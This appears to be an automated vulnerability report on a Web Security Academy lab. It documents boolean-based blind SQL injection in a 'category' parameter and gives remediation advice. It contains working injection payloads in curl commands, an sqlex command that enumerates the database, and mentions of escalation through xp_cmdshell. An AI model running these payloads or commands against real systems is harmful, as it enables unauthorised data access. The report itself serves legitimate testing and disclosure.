# SQL Injection in `category` parameter (0a2800f804156c728232e36700ed008a.web-security-academy.net)

**Severity:** high  
**CVSS 3.1:** 9.8 (CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H)  
**CWE:** CWE-89: Improper Neutralization of Special Elements used in an SQL Command  
**Confidence:** confirmed

## Summary

The `category` GET parameter of `https://0a2800f804156c728232e36700ed008a.web-security-academy.net/filter?category=Pets` is vulnerable to boolean-based blind SQL injection. User input reaches the SQL query without parameterisation, allowing an unauthenticated attacker to read arbitrary data from the Oracle back-end.

## Steps to Reproduce

1. Send the request with a **true** condition injected:

```bash
curl -sS -k -i 'https://0a2800f804156c728232e36700ed008a.web-security-academy.net/filter?category=Pets%27%20OR%2008197%3D8197--%20wXyW'
```

2. Send the identical request with a **false** condition — one bit of the injected expression flipped, everything else unchanged:

```bash
curl -sS -k -i 'https://0a2800f804156c728232e36700ed008a.web-security-academy.net/filter?category=Pets%27%20OR%201%3D2--%20wXyW'
```

3. The two responses differ. Because the only difference between the requests is the truth value of an SQL expression, the expression is being evaluated by the database.

4. The injected expression is:

```sql
' OR 08197=8197-- wXyW
```

5. Observed evidence: resumed from session: true/false split recorded at detection time

## Reproduction with sqlex

```bash
sqlex -u 'https://0a2800f804156c728232e36700ed008a.web-security-academy.net/filter?category=Pets' --dbms "Oracle" --technique B --banner --current-user --current-db -b
```

## Impact

An attacker can enumerate and exfiltrate the contents of the database, including any credentials, session material, and personal data it holds. Depending on the privileges of the database account, this can be escalated to file read/write on the database host and, with stacked queries or `COPY ... TO PROGRAM` / `xp_cmdshell`, to remote code execution.

## Remediation

Use parameterised queries (prepared statements) for every query that incorporates user input. Where the untrusted value is an identifier rather than a literal, validate it against an allow-list. Escaping and WAF filtering are not sufficient mitigations. Additionally, run the application's database account with the least privilege required.
